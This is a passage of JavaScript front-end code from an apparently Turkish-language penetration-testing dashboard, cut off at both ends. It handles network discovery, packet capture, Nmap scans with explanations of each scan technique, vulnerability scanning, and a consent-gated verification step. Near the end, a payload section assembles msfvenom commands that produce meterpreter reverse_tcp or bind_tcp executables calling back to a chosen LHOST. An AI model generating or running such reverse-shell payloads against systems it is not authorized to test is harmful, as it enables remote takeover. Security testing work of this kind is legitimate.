        const list = Array.isArray(devs) ? devs : [];
        if(net.ip) updateNetworkDisplay(net);
        if(list.length) updateDeviceList(list);

        if(logEl) {
          let txt = '[*] Network discovery çalışıyor...\n';
          txt += '[+] Network: ' + (net.ip||'--') + '/' + (net.cidr||24) + '\n';
          txt += '[+] Gateway: ' + (net.gateway||'--') + '\n';
          txt += '[+] Interface: ' + (net.interface||'--') + '\n';
          txt += '[+] Cihaz sayısı: ' + list.length + '\n';
          list.forEach(d => {
            txt += '    ' + d.ip + '  MAC:' + (d.mac||'--') +
                   '  Sahip:' + (d.owner||'--') +
                   '  Tür:' + (d.device_type||d.type||'--') + '\n';
          });
          logEl.textContent = txt;
        }

        const running = (tasks?.active||[]).some(t => t.tool === 'network_discover');
        if((!running && list.length) || attempts >= 30) {
          clearInterval(timer);
          if(spinner) spinner.style.display='none';
          clog('network','Keşif tamamlandı (' + list.length + ' cihaz)','ok');
        }
      } catch(e) {
        if(logEl) logEl.textContent += '[!] ' + e.message + '\n';
      }
    }, 2000);
  } catch(e) {
    if(spinner) spinner.style.display='none';
    clog('network','Keşif hatası: ' + e.message, 'err');
    if(logEl) logEl.textContent += '[!] Error: ' + e.message + '\n';
  }
};

// ── PACKET CAPTURE ───────────────────────────────────────────────────────────
window.startCapture = async function() {
  const iface = $('pkt-interface')?.value||'';
  const filter = $('pkt-filter')?.value||'';
  const el=$('cap-status'); if(el) { el.textContent='BAŞLATILIYOR'; el.style.color='var(--w)'; }
  try {
    const data = await api('/api/capture/start',{method:'POST',body:{interface:iface,filter,count:500}});
    if(data?.status==='error') throw new Error(data.error||'Yakalama başlatılamadı');
    if(data) clog('capture',`Capture başladı · ${data.backend} · ${data.interface||'default'}${data.filter?' · '+data.filter:''}`,'ok');
    loadCaptureStatus();
  } catch(e) {
    if(el) { el.textContent='YAKALAMA HATASI'; el.style.color='var(--r)'; }
    clog('capture',`Capture başlatılamadı: ${e.message}`,'err');
  }
};

window.stopCapture = async function() {
  await api('/api/capture/stop',{method:'POST'});
  const el=$('cap-status'); if(el) { el.textContent='DURDU'; el.style.color='var(--w)'; }
  clog('capture','Capture durduruldu','info');
};

window.clearPackets = function() {
  packets=[];
  setHTML('pkt-list','<div style="padding:40px;text-align:center;color:var(--td)">Cleared</div>');
  updateProtoChart();
};

function addPacket(pkt) {
  packets.unshift(pkt);
  if(packets.length>2000) packets.pop();

  const list=$('pkt-list');
  if(!list) return;
  if(list.children.length===1 && list.children[0].style?.textAlign==='center') list.innerHTML='';

  const proto=(pkt.proto||pkt.protocol||'OTHER').toUpperCase();
  const pbMap={TCP:'pkt-proto tcp',UDP:'pkt-proto udp',ICMP:'pkt-proto icmp',ARP:'pkt-proto tcp'};
  const pbCls=pbMap[proto]||'pkt-proto';
  const src=pkt.src||pkt.src_ip||'--';
  const dst=pkt.dst||pkt.dst_ip||'--';
  const ts=new Date((pkt.timestamp||pkt.time||Date.now()/1000)*1000).toLocaleTimeString('tr-TR',{hour12:false});

  const row=document.createElement('div');
  row.className='pkt-item';
  row.innerHTML=`<div class="pkt-time">${ts}</div><div class="pkt-src">${esc(src)}</div><div class="pkt-dst">${esc(dst)}</div><div><span class="${pbCls}">${proto}</span></div><div class="pkt-len">${pkt.length||'--'}</div><div style="color:var(--td);font-size:10px">${(pkt.src_port||'')}${pkt.dst_port?'→'+pkt.dst_port:''}</div><div class="pkt-info">${esc(pkt.info||pkt.raw||'')}</div>`;
  row.onclick=()=>{
    document.querySelectorAll('.pkt-item.selected').forEach(r=>r.classList.remove('selected'));
    row.classList.add('selected');
    const det=$('pkt-details');
    if(det) det.textContent=JSON.stringify(pkt,null,2);
  };

  list.insertBefore(row,list.firstChild);
  while(list.children.length>500) list.removeChild(list.lastChild);

  protoStats[proto]=(protoStats[proto]||0)+1;
  updateProtoChart();
}

// ── NMAP ─────────────────────────────────────────────────────────────────────
window.loadNmapToolStatus = async function() {
  try {
    const d=await api('/api/tools/status')||{};
    const t=d.nmap||{};
    const text=t.available
      ? `Nmap KURULU\nYol: ${t.path||'-'}\nSürüm: ${t.version||'-'}`
      : `Nmap YOK — gerçek tarama çalışmaz (fail-closed)\n${d.note||''}`;
    const el=$('nmap-tool-status'); if(el) el.textContent=text;
  } catch(e) {
    const el=$('nmap-tool-status'); if(el) el.textContent='Nmap durumu alınamadı: '+e.message;
  }
};

window.selectNmapProfile = function(profile) {
  currentNmapProfile = profile;
  document.querySelectorAll('.nmap-profile-btn').forEach(b=>{
    b.classList.toggle('active', b.dataset.profile===profile);
  });
  const customField=$('nmap-custom-ports-field');
  if(customField) customField.style.display = profile==='custom'?'block':'none';
  const portMap={quick:'1-100',standard:'1-1000',full:'1-65535'};
  if(profile!=='custom') setVal('nmap-ports', portMap[profile]||'1-1000');
};

// Nmap Reference Guide teknik özetleri (nmap.org/book/man-port-scanning-techniques.html)
const NMAP_TECH_INFO = {
  syn: 'TCP SYN (-sS): Varsayılan. Yarım açık bağlantı; open / closed / filtered ayrımı yapar, tam TCP handshake tamamlanmaz.',
  connect: 'TCP Connect (-sT): İşletim sisteminin connect() çağrısını kullanır. Raw packet yetkisi gerekmez; daha yavaş ve hedef loglarına düşer.',
  udp: 'UDP (-sU): DNS/SNMP/DHCP gibi UDP servisleri. ICMP port-unreachable kapalıyı gösterir; yanıt yoksa open|filtered. -sV ile ayrım kolaylaşır.',
  sctp_init: 'SCTP INIT (-sY): SCTP karşılığı SYN taraması; INIT-ACK açık, ABORT kapalı demektir. Çoğunlukla SS7/SIGTRAN sistemlerinde görülür.',
  null: 'NULL (-sN): TCP bayrağı yok. RFC 793 uyan sistemlerde kapalı port RST döner, açık port sessiz kalır. Windows çoğunlukla yanlış sonuç verir.',
  fin: 'FIN (-sF): Sadece FIN bayrağı. NULL/XMAS ile aynı mantık; açık port no-response, kapalı port RST.',
  xmas: 'XMAS (-sX): FIN+PSH+URG bayrakları. Paket "Noel ağacı" gibi yanar; RFC 793 davranışına bağlıdır.',
  ack: 'ACK (-sA): Açık port bulmaz; firewall kural haritası çıkarır. RST = unfiltered, yanıt yok/ICMP hata = filtered.',
  window: 'Window (-sW): ACK gibidir ama RST TCP window alanına bakar. Bazı sistemlerde açık/kapalı ayrımı yapar; her sistemde güvenilmez.',
  maimon: 'Maimon (-sM): FIN/ACK probu. BSD türevlerinde açık port paketi sessizce düşürür; diğer sistemlerde RST döner.',
  custom: 'Custom (--scanflags): URG/ACK/PSH/RST/SYN/FIN birleşimi. Nmap temel tip olarak SYN kullanır; bayraklar tamamen sizin belirttiğiniz gibidir.',
  sctp_cookie: 'SCTP COOKIE ECHO (-sZ): Açık port sessiz kalır, kapalı port ABORT döner. Açık ile filtered ayrımı yapılamaz.',
  idle: 'Idle (-sI): Zombie hostun IP ID dizisini yan kanal olarak kullanır; hedefe kendi IP\'nizden paket gitmez. Zombie yetki kapsamında olmalı.',
  protocol: 'IP Protocol (-sO): TCP/UDP portu değil, IP protokol numaraları taranır (ICMP, IGMP, TCP, UDP...). -p protokol numarası seçer.',
  ftp_bounce: 'FTP Bounce (-b): Deprecated. Yetkili bir FTP relay üzerinden port tarar; çoğu modern sunucuda kapalıdır. Relay mutlaka yetki kapsamında olmalı.',
  ping: 'Ping Sweep (-sn): Sadece host keşfi, port taraması yok. -P* probeleri ve --traceroute / host NSE ile birleştirilebilir.',
  list: 'List Scan (-sL): Hedefe paket göndermez; sadece adres/host listesi ve ters DNS üretir. Port/OS/script seçenekleriyle birleşmez.'
};

window.updateNmapTechnique = function() {
  const t = $('nmap-technique')?.value || 'syn';
  const info = $('nmap-technique-info');
  if (info) info.textContent = NMAP_TECH_INFO[t] || NMAP_TECH_INFO.syn;

  const field = $('nmap-extra-field');
  const label = $('nmap-extra-label');
  const input = $('nmap-extra-value');
  let key = '', labelText = '', placeholder = '';
  if (t === 'idle') {
    key = 'zombie'; labelText = 'Zombie host [:probe port] (-sI)'; placeholder = '192.168.1.10:80';
  } else if (t === 'ftp_bounce') {
    key = 'relay'; labelText = 'FTP relay (-b)'; placeholder = 'anonymous:-wwwuser@192.168.1.5:21';
  } else if (t === 'custom') {
    key = 'scanflags'; labelText = 'TCP bayrakları (--scanflags)'; placeholder = 'URGACKPSHRSTSYNFIN';
  }
  if (field) field.style.display = key ? 'block' : 'none';
  if (label) label.textContent = labelText;
  if (input) { input.dataset.key = key; input.placeholder = placeholder; }
};

window.startNmapScan = async function() {
  // Target: select box VEYA text input
  const sel   = $('nmap-target-sel')?.value;
  const input = $('nmap-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please enter or select a target'); return; }

  const portMap={quick:'1-100',standard:'1-1000',full:'1-65535'};
  const ports = currentNmapProfile==='custom'
    ? ($('nmap-ports')?.value||'1-1000')
    : (portMap[currentNmapProfile]||'1-1000');

  const technique = $('nmap-technique')?.value||'syn';
  const extraInput = $('nmap-extra-value');
  const extraKey = extraInput?.dataset?.key||'';
  const extraValue = extraInput?.value?.trim()||'';
  if(['idle','ftp_bounce','custom'].includes(technique) && !extraValue) {
    alert('Bu teknik için ek parametre gerekli: ' + ($('nmap-extra-label')?.textContent||'parametre'));
    return;
  }
  const probeMap={
    'nmap-disc-syn':'syn', 'nmap-disc-ack':'ack', 'nmap-disc-udp':'udp',
    'nmap-disc-sctp':'sctp', 'nmap-disc-icmp-echo':'icmp_echo',
    'nmap-disc-icmp-ts':'icmp_timestamp', 'nmap-disc-icmp-mask':'icmp_mask',
    'nmap-disc-proto':'protocol'
  };
  const discoveryProbes=Object.keys(probeMap).filter(id=>$(id)?.checked).map(id=>probeMap[id]);

  btn('nmap-btn',true);
  const stopBtn=$('nmap-stop-btn'); if(stopBtn) stopBtn.disabled=false;
  setText('nmap-status','Scanning');
  setText('nmap-ports-found','0');
  setProgress('nmap-progress',0);
  setHTML('nmap-results','<div style="padding:32px;text-align:center;color:var(--td)"><span class="sp"></span> Scanning...</div>');
  setHTML('nmap-scan-info',`Scanning ${target} | technique: ${technique} | ports: ${ports}`);

  clog('nmap',`Scan başladı: ${target} | ${technique} | ${ports}`,'info');

  const data = await api('/api/nmap/scan',{method:'POST',body:{
    target, ports,
    scan_type: technique,
    zombie: extraKey==='zombie' ? extraValue : undefined,
    relay: extraKey==='relay' ? extraValue : undefined,
    scanflags: extraKey==='scanflags' ? extraValue : undefined,
    combine_udp: $('nmap-combine-udp')?.checked===true,
    combine_sctp: $('nmap-combine-sctp')?.checked===true,
    discovery_probes: discoveryProbes,
    discovery_ports: $('nmap-discovery-ports')?.value?.trim()||'80,443',
    discovery_udp_ports: $('nmap-discovery-udp-ports')?.value?.trim()||'40125',
    discovery_sctp_ports: '80',
    discovery_protocols: $('nmap-discovery-protocols')?.value?.trim()||'1,2,4',
    ping_only: $('nmap-disc-ping-only')?.checked===true,
    disable_arp_ping: $('nmap-disc-no-arp')?.checked===true,
    host_discovery: $('nmap-host-discovery')?.checked !== false,
    os_detect: $('nmap-os')?.checked !== false,
    service_scan: $('nmap-service')?.checked !== false,
    script_scan: $('nmap-scripts')?.checked !== false,
    security_audit: $('nmap-audit')?.checked !== false,
    traceroute: $('nmap-traceroute')?.checked === true,
    reason: $('nmap-reason')?.checked !== false,
    timing: $('nmap-timing')?.value||'4',
    max_rate: $('nmap-max-rate')?.value||'',
    max_retries: $('nmap-max-retries')?.value||'',
    timeout: parseInt($('nmap-timeout')?.value||180)
  }});

  if(data?.scan_id) {
    activeTasks[data.scan_id]={tool:'nmap',target};
    pollNmap(data.scan_id);
  } else {
    btn('nmap-btn',false);
    const reason=data?.message||data?.error||data?.reason||'bilinmeyen hata';
    setText('nmap-status','Error');
    setHTML('nmap-results',`<div style="padding:24px;color:var(--r)">Nmap başlatılamadı: ${esc(reason)}</div>`);
    setHTML('nmap-scan-info',`Hata: ${esc(reason)}`);
    clog('nmap',`Nmap başlatılamadı: ${reason}`,'err');
  }
};

window.stopNmapScan = async function() {
  const btn = $('nmap-stop-btn');
  if(btn) btn.disabled = true;
  // Find active scan id
  const keys = Object.keys(activeTasks||{});
  let scanId = null;
  for(const k of keys) { if(activeTasks[k]?.tool==='nmap') { scanId=k; break; } }
  if(!scanId) { clog('nmap','No active scan to stop','warn'); return; }
  await api(`/api/nmap/cancel/${scanId}`, {method:'POST'});
  const nmapBtn = $('nmap-btn');
  if(nmapBtn) nmapBtn.disabled = false;
  setText('nmap-status','Durduruldu');
  clog('nmap','⏹ Scan durduruluyor...','warn');
};

window.scanCurrentNetwork = function() {
  if(!network) { alert('Önce "Discover Network" yapın'); return; }
  setVal('nmap-target', network.gateway||network.ip);
  selectNmapProfile('standard');
  window.startNmapScan();
};

async function pollNmap(scanId) {
  const interval = setInterval(async()=>{
    const r = await api(`/api/nmap/status/${scanId}`);
    if(!r) return;
    if(r.status==='completed'||r.status==='error'||r.status==='cancelled') {
      clearInterval(interval);
      btn('nmap-btn',false);
      const stopBtn=$('nmap-stop-btn'); if(stopBtn) stopBtn.disabled=true;
      if(r.status==='cancelled') {
        setText('nmap-status','Durduruldu');
      } else if(r.status==='error') {
        setText('nmap-status','Error: '+(r.error||'unknown'));
        setHTML('nmap-results',`<div style="padding:24px;color:var(--r)">Nmap hatası: ${esc(r.error||'unknown')}</div>`);
        setHTML('nmap-scan-info',JSON.stringify({error:r.error,detail:r.detail},null,2));
        clog('nmap','Scan error: '+(r.error||'unknown'),'err');
      } else {
        setText('nmap-status','Done');
        setProgress('nmap-progress',100);
        if(r.open_ports) renderNmapResults(r);
      }
      delete activeTasks[scanId];
      refreshTaskCount();
    }
  }, 2000);
}

function handleNmapWS(event, data) {
  if(event==='nmap_progress') {
    setProgress('nmap-progress', data.progress||0);
    setText('nmap-status','Scanning');
    const stage = data.stage ? String(data.stage).toUpperCase() : 'SCAN';
    setText('nmap-stage', stage + (data.detail ? ' — ' + data.detail : ''));
    const cp = data.current_port || data.scanned || 0;
    clog('nmap',`[${stage}] ${data.detail||`Port ${cp} tarandı (${data.scanned||0}/${data.total||0})`}`,'info');
  }
  if(event==='nmap_audit') {
    renderNmapAudit(data);
    clog('nmap',`Güvenlik denetimi: ${data.summary?.total||0} bulgu, skor ${data.summary?.score??'-'}`,'warn');
  }
  if(event==='nmap_port_found') {
    clog('nmap',`Açık port: ${data.port} (${data.service||'unknown'})`,'ok');
  }
  if(event==='nmap_error') {
    btn('nmap-btn',false);
    const sb=$('nmap-stop-btn'); if(sb) sb.disabled=true;
    const msg=data.detail?.message||data.error||'unknown';
    setText('nmap-status','Error: '+(data.error||'unknown'));
    setHTML('nmap-results',`<div style="padding:24px;color:var(--r)">Nmap hatası: ${esc(msg)}</div>`);
    setHTML('nmap-scan-info',JSON.stringify(data.detail||{},null,2));
    if(data.scan_id) { delete activeTasks[data.scan_id]; refreshTaskCount(); }
    clog('nmap','Nmap hatası: '+msg,'err');
  }
  if(event==='nmap_cancelled') {
    btn('nmap-btn',false);
    const sb=$('nmap-stop-btn'); if(sb) sb.disabled=true;
    setText('nmap-status','Durduruldu');
    setHTML('nmap-results','<div style="padding:32px;text-align:center;color:var(--td)">⏹ Scan durduruldu</div>');
    setHTML('nmap-scan-info',`Scan durduruldu${data.results?.target ? ' | '+data.results.target : ''}`);
    clog('nmap','⏹ Scan durduruldu','warn');
    if(data.scan_id) { delete activeTasks[data.scan_id]; refreshTaskCount(); }
  }
  if(event==='nmap_complete') {
    btn('nmap-btn',false);
    setText('nmap-status','Done');
    setProgress('nmap-progress',100);
    renderNmapResults(data.results||data);
    clog('nmap','✅ Scan tamamlandı','ok');
  }
}

function renderNmapAudit(data) {
  const vulns = data.vulnerabilities||[];
  const el=$('nmap-audit-result');
  if(!el) return;
  if(!vulns.length) { el.textContent='No security findings.'; return; }
  el.innerHTML = `<div style="margin-bottom:10px;color:var(--w)">Risk score: ${data.summary?.score??'-'} | Findings: ${vulns.length}</div>` +
    vulns.map(v=>`
      <div class="al al-${v.severity||'info'}" style="margin-bottom:8px">
        <div class="al-t">${v.port||'?'}/tcp — ${esc(v.title||'')} [${esc(v.severity||'info')}] ${v.cve?esc(v.cve):''}</div>
        <div class="al-d">${esc(v.description||'')}</div>
        <div class="al-d" style="color:var(--td)">Kanıt: ${esc(v.evidence||'')}</div>
        <div class="al-d" style="color:var(--g)">Çözüm: ${esc(v.remediation||'')}</div>
      </div>
    `).join('');
}

function renderHostDiscovery(data) {
  const el=$('nmap-host-result');
  if(!el || !data) return;
  const h = data.host_discovery || {};
  const hosts = data.hosts || [];
  el.innerHTML = `
    <div style="line-height:1.8">
      <div><b>Host:</b> ${esc(h.target||data.target||'')} — <span style="color:${h.alive?'var(--g)':'var(--r)'}">${h.alive?'ONLINE':'OFFLINE'}</span> (${h.latency_ms??'-'} ms)</div>
      <div><b>Hostname:</b> ${esc(h.hostname||h.netbios||'-')}</div>
      <div><b>MAC / Vendor:</b> ${esc(h.mac||'-')} ${h.vendor&&h.vendor!=='Unknown'?'('+esc(h.vendor)+')':''}</div>
      <div><b>Device:</b> ${esc(h.device_type||'-')}</div>
      <div><b>OS:</b> ${esc(h.os?.name||'-')} ${h.os?.accuracy!=null?'('+esc(h.os.accuracy)+'%)':''}</div>
      <div><b>Kaynak:</b> ${esc(h.source||'-')}</div>
      <div><b>Keşfedilen host:</b> ${hosts.length ? hosts.map(x=>esc(x)).join(', ') : '-'}</div>
    </div>
  `;
}

function renderNmapResults(data) {
  const ports = data.open_ports||[];
  setText('nmap-ports-found', ports.filter(p=>p.state==='open').length);
  setText('nmap-stage','Tamamlandı');
  if(data.command) setText('nmap-command',data.command);
  if(data.raw_excerpt) setText('nmap-raw',data.raw_excerpt);
  if(data.summary||data.scan_flags) {
    setHTML('nmap-scan-info',`<pre style="margin:0;white-space:pre-wrap">${esc(JSON.stringify({flags:data.scan_flags,summary:data.summary},null,2))}</pre>`);
  }

  renderHostDiscovery(data);

  const osEl=$('nmap-os-result');
  if(osEl) {
    if(data.os_guess) {
      const g=data.os_guess;
      osEl.textContent=`${g.name||'Unknown'} · ${g.method||'nmap -O'}${g.accuracy!=null?' · accuracy '+g.accuracy+'%':''}`;
    } else if(Array.isArray(data.os_matches) && data.os_matches.length) {
      osEl.textContent=data.os_matches.map(o=>`${o.name||'?'} (${o.accuracy??'-'}%)`).join('\n');
    } else {
      osEl.textContent='Nmap OS sonucu yok (-O kapalı olabilir).';
    }
  }
  if(data.scripts && Object.keys(data.scripts).length) {
    const scEl=$('nmap-scripts-result');
    if(scEl) scEl.textContent=JSON.stringify(data.scripts,null,2);
  }
  if(data.vulnerabilities) renderNmapAudit(data);

  const trEl=$('nmap-trace-result');
  if(trEl) {
    const hops=data.traceroute||[];
    trEl.textContent = hops.length ? hops.map(h=>`${h.hop||''}  ${h.ip||h.host||''}  ${h.rtt||h.time||''}`).join('\n') : 'Traceroute verisi yok';
  }

  const el=$('nmap-results');
  if(!el) return;
  if(!ports.length) {
    el.innerHTML='<div style="padding:32px;text-align:center;color:var(--td)">No open ports found</div>';
    clog('nmap','Scan tamamlandı - açık port bulunamadı','warn');
    return;
  }
  el.innerHTML = ports.map(p=>`
    <div class="scan-result-port ${p.state||'open'}">
      <div class="port-state ${p.state||'open'}">${p.state||'open'}${p.protocol?`/${esc(p.protocol)}`:''}</div>
      <div class="port-num">${p.port}</div>
      <div class="port-service">${esc(p.service||'--')}${p.version?' '+esc(p.version):''}</div>
      <div class="port-banner">${esc([p.banner,p.reason,Array.isArray(p.cpe)?p.cpe.join(' '):'',Array.isArray(p.scripts)?p.scripts.map(s=>s.id).join(', '):''].filter(Boolean).join(' | '))}</div>
    </div>
  `).join('');

  ports.filter(p=>p.state==='open').forEach(p=>{
    clog('nmap',`${p.port}/tcp OPEN ${p.service||''} ${p.version||''} ${p.banner||''}`,'ok');
  });
}

// ── VULN SCAN ─────────────────────────────────────────────────────────────────
window.startVulnScan = async function() {
  const sel    = $('vuln-sel')?.value;
  const input  = $('vuln-target')?.value?.trim();
  const target = input||sel;
  if(!target) { alert('Please select or enter a target'); return; }
  if(currentVulnTask) { clog('vulnerability_scanner','Zafiyet taraması zaten çalışıyor','warn'); return; }

  const profile = $('vuln-profile')?.value || 'standard';
  const customPorts = $('vuln-ports')?.value?.trim();
  const ports = profile==='custom' ? (customPorts||'21,22,80,443,3389') : profile;

  btn('vuln-btn',true);
  stopBtn('vuln-stop-btn',false);
  setProgress('vuln-progress',5);
  setText('vuln-stage','Başlatılıyor');
  setText('vuln-found','0');
  setText('vuln-severity','-');
  setHTML('vuln-host-info','<span class="sp"></span> Host keşfi yapılıyor...');
  setHTML('vuln-summary','-');
  setHTML('vuln-results','<div style="padding:20px;color:var(--td)"><span class="sp"></span> Servis/zafiyet taraması...</div>');

  const data = await api('/api/vuln',{method:'POST',body:{target,profile,ports}});
  if(data?.task_id) {
    currentVulnTask=data.task_id;
    activeTasks[data.task_id]={tool:'vuln',target};
    clog('vulnerability_scanner',`Zafiyet taraması: ${target} | profil: ${profile}`,'info');
    const iv=setInterval(async()=>{
      const st=await api(`/api/vuln/status/${encodeURIComponent(currentVulnTask)}`);
      if(!st || ['cancelled','completed','error'].includes(st.status)) {
        clearInterval(iv);
        if(st?.status==='cancelled') handleVulnCancelled({task_id:currentVulnTask,target});
        else if(st?.status==='completed') handleVulnComplete(st);
        else { currentVulnTask=null; btn('vuln-btn',false); stopBtn('vuln-stop-btn',true); setText('vuln-stage',st?.error?'Error':'Bitti'); }
      } else {
        if(st.progress!=null) setProgress('vuln-progress',st.progress);
        if(st.stage) setText('vuln-stage',st.stage);
      }
    },1000);
  } else { btn('vuln-btn',false); stopBtn('vuln-stop-btn',true); }
};

window.stopVulnScan = async function() {
  if(!currentVulnTask) { clog('vulnerability_scanner','Aktif zafiyet taraması yok','warn'); return; }
  const res=await cancelTask(currentVulnTask);
  if(res?.status==='stopped') {
    setHTML('vuln-results','<div style="padding:20px;color:var(--w)">⏹ Durduruluyor...</div>');
    clog('vulnerability_scanner','⏹ Zafiyet taraması durduruluyor','warn');
  }
};

function handleVulnWS(event, data) {
  if(event==='vuln_progress') {
    if(data.progress!=null) setProgress('vuln-progress',data.progress);
    if(data.stage) setText('vuln-stage',data.stage);
    if(data.detail) clog('vulnerability_scanner',data.detail,'info');
  }
  if(event==='vuln_finding') {
    const f=data.finding||{};
    clog('vulnerability_scanner',`${f.port||'?'}/tcp ${f.title||''} [${f.severity||'info'}]`,'warn');
  }
}

function handleVulnComplete(data) {
  currentVulnTask=null;
  btn('vuln-btn',false);
  stopBtn('vuln-stop-btn',true);
  setProgress('vuln-progress',100);
  const cveWarning = data.cve_warning ? String(data.cve_warning) : '';
  setText('vuln-stage', cveWarning ? 'Tamamlandı — CVE veri kaynağı uyarısı' : 'Tamamlandı');
  const vulns = data.vulnerabilities||[];
  const services = data.services||[];
  setText('vuln-found', vulns.length);
  setText('vuln-severity', cveWarning && !vulns.length ? 'UNKNOWN' : (data.summary?.grade || (vulns.some(v=>v.severity==='high'||v.severity==='critical')?'HIGH':vulns.some(v=>v.severity==='medium')?'MED':vulns.length?'LOW':'NONE')));
  if(cveWarning) clog('vulnerability_scanner', `CVE veri kaynağı uyarısı: ${cveWarning}`, 'err');

  const hostEl=$('vuln-host-info');
  if(hostEl) {
    const h=data.host||{};
    hostEl.innerHTML=`
      <div style="line-height:1.8">
        <div><b>Host:</b> ${esc(h.target||data.target||'')} — <span style="color:${h.alive?'var(--g)':'var(--r)'}">${h.alive?'ONLINE':'OFFLINE'}</span> (${h.latency_ms??'-'} ms)</div>
        <div><b>OS:</b> ${esc(h.os?.name||'-')} ${h.os?.confidence?'('+esc(h.os.confidence)+')':''}</div>
        <div><b>Hostname:</b> ${esc(h.hostname||h.netbios||'-')}</div>
        <div><b>Açık servis:</b> ${services.length ? services.map(s=>`${s.port}/${esc(s.service||'')}${s.version?' '+esc(s.version):''}`).join(', ') : '-'}</div>
      </div>`;
  }

  const sumEl=$('vuln-summary');
  if(sumEl) {
    const s=data.summary||{};
    const cveSrc = data.cve_source ? ` | CVE kaynağı: ${data.cve_source}` : '';
    sumEl.textContent=`Risk skoru: ${s.score??'-'}/100 (${s.grade||'-'}) | Critical ${s.critical||0} · High ${s.high||0} · Medium ${s.medium||0} · Low ${s.low||0} · Info ${s.info||0}${cveSrc} | Süre: ${data.duration??'-'}s${cveWarning ? ` | ⚠ ${cveWarning}` : ''}`;
  }

  const el=$('vuln-results');
  if(!el) return;
  const warnHtml = cveWarning ? `<div class="al al-high" style="margin-bottom:8px;border-color:var(--w)">
      <div class="al-t">⚠ CVE veri kaynağı uyarısı${data.cve_warning_code?' ['+esc(data.cve_warning_code)+']':''}</div>
      <div class="al-d">${esc(cveWarning)}</div>
      <div class="al-d" style="color:var(--td)">Kaynak: ${esc(data.cve_source||'-')}</div>
    </div>` : '';
  if(!vulns.length) { el.innerHTML = warnHtml || 'No vulnerabilities found.'; return; }
  el.innerHTML = warnHtml + vulns.map(v=>`
    <div class="al al-${v.severity||'info'}" style="margin-bottom:8px">
      <div class="al-t">${v.port||'?'}/tcp — ${esc(v.service||'')} · ${esc(v.title||'')} [${esc(v.severity||'info')}]${v.cve?' '+esc(v.cve):''}</div>
      <div class="al-d">${esc(v.description||'')}</div>
      <div class="al-d" style="color:var(--td)">Kanıt: ${esc(v.evidence||'')}</div>
      <div class="al-d" style="color:var(--g)">Çözüm: ${esc(v.remediation||'')}</div>
    </div>
  `).join('');
  clog('vulnerability_scanner',`${data.target}: ${vulns.length} bulgu, skor ${data.summary?.score??'-'}`,'warn');
}

function handleVulnCancelled(data) {
  currentVulnTask=null;
  btn('vuln-btn',false);
  stopBtn('vuln-stop-btn',true);
  setProgress('vuln-progress',0);
  setText('vuln-stage','Durduruldu');
  setText('vuln-found','0');
  setHTML('vuln-results',`<div style="padding:20px;color:var(--w)">⏹ Tarama durduruldu${data?.target?' — '+esc(data.target):''}</div>`);
  clog('vulnerability_scanner',`⏹ Zafiyet taraması durduruldu${data?.target?' — '+data.target:''}`,'warn');
}

// ── VULN AKTİF DOĞRULAMA (AttackBase — zararsız) ──────────────────────────────
window.runVulnVerify = async function(){
  const action=$('vuln-verify-action')?.value||'admin_surface_probe';
  const target=($('vuln-verify-target')?.value||'').trim();
  if(!target){ setHTML('vuln-verify-result','Hedef gerekli.'); return; }
  const params={};
  const port=Number($('vuln-verify-port')?.value||'');
  if(Number.isFinite(port)&&port>0) params.port=port;
  const path=($('vuln-verify-path')?.value||'').trim();
  if(path) params.path=path;
  const ports=($('vuln-verify-ports')?.value||'').trim();
  if(ports) params.ports=ports;
  const scheme=($('vuln-verify-scheme')?.value||'').trim();
  if(scheme) params.scheme=scheme;
  const consent=$('vuln-verify-consent')?.checked===true;
  const authorized=$('vuln-verify-authorized')?.checked===true;
  btn('vuln-verify-btn',true);
  setHTML('vuln-verify-result','<span class="sp"></span> AttackBase doğrulaması çalışıyor...');
  const d=await api('/api/vuln/verify',{method:'POST',body:{action,target,consent,authorized,params}});
  btn('vuln-verify-btn',false);
  renderJson('vuln-verify-result',d||{error:'no_response'});
  if(d?.status==='completed'&&d?.confidence==='confirmed'){
    clog('vulnerability_scanner',`AttackBase doğrulaması tamamlandı: ${action} @ ${target} (confirmed, ${Array.isArray(d.findings)?d.findings.length:0} bulgu)`,'warn');
  } else {
    clog('vulnerability_scanner',`AttackBase doğrulaması reddedildi/başarısız: ${d?.reason||d?.error||'bilinmeyen'}`,'err');
  }
};

window.loadVulnVerifications = async function(){
  const d=await api('/api/vuln/verifications');
  renderJson('vuln-verify-result',d||{error:'no_response'});
};

// ── PAYLOAD ───────────────────────────────────────────────────────────────────
function payloadModule(type, platform, arch) {
  const suffix = type === 'bind_tcp' ? 'meterpreter/bind_tcp' : 'meterpreter/reverse_tcp';
  if(platform === 'multi') return `python/${suffix}`;
  const archSeg = arch === 'x64' ? 'x64/' : arch === 'arm' ? 'armle/' : '';
  return `${platform}/${archSeg}${suffix}`;
}

function payloadFormat(platform) {
  if(platform === 'windows') return { fmt:'exe', file:'payload.exe' };
  if(platform === 'linux')   return { fmt:'elf', file:'payload.elf' };
  return { fmt:'py', file:'payload.py' };
}

window.generatePayload = async function() {
  const outEl  = $('payload-output');
  const infoEl = $('payload-info');
  const copyBtn= $('payload-copy');
  btn('payload-btn',true);
  if(copyBtn) copyBtn.disabled=true;

  try {
    const lhost = ($('payload-lhost')?.value || network?.ip || '').trim();
    const lportRaw = ($('payload-lport')?.value || '4444').toString().trim();
    const lport = Number(lportRaw);
    const payType = $('payload-type')?.value || 'reverse_tcp';
    const platform = $('payload-platform')?.value || 'windows';
    const arch = $('payload-arch')?.value || 'x64';

    if(!lhost || !/^[A-Za-z0-9._-]+$/.test(lhost)) {
      setVal('payload-output','');
      setHTML('payload-info','<span class="err">✗ Geçerli bir LHOST girin (IPv4 veya hostname).</span>');
      return;
    }
    if(!Number.isInteger(lport) || lport < 1 || lport > 65535) {
      setVal('payload-output','');
      setHTML('payload-info','<span class="err">✗ LPORT 1-65535 aralığında olmalı.</span>');
      return;
    }

    const module = payloadModule(payType, platform, arch);
    const { fmt, file } = payloadFormat(platform);
    const options = payType === 'bind_tcp' ? `LPORT=${lport}` : `LHOST=${lhost} LPORT=${lport}`;
    const cmd = `msfvenom -p ${module} ${options} -f ${fmt} -o ${file}`;

    setVal('payload-output', cmd);
    setHTML('payload-info', [
      '<span class="ok">✓ Payload komutu hazır (dosya oluşturulmadı)</span>',
      `Type: ${esc(payType)}`,
      `Platform: ${esc(platform)} / ${esc(arch)}`,
      `LHOST: ${esc(lhost)}`,
      `LPORT: ${esc(String(lport))}`,
      `Module: ${esc(module)}`,
      `Output: ${esc(file)}`
    ].join('\n'));
    if(copyBtn) copyBtn.disabled=false;
    clog('payload',`Komut hazır: ${module}`,'ok');

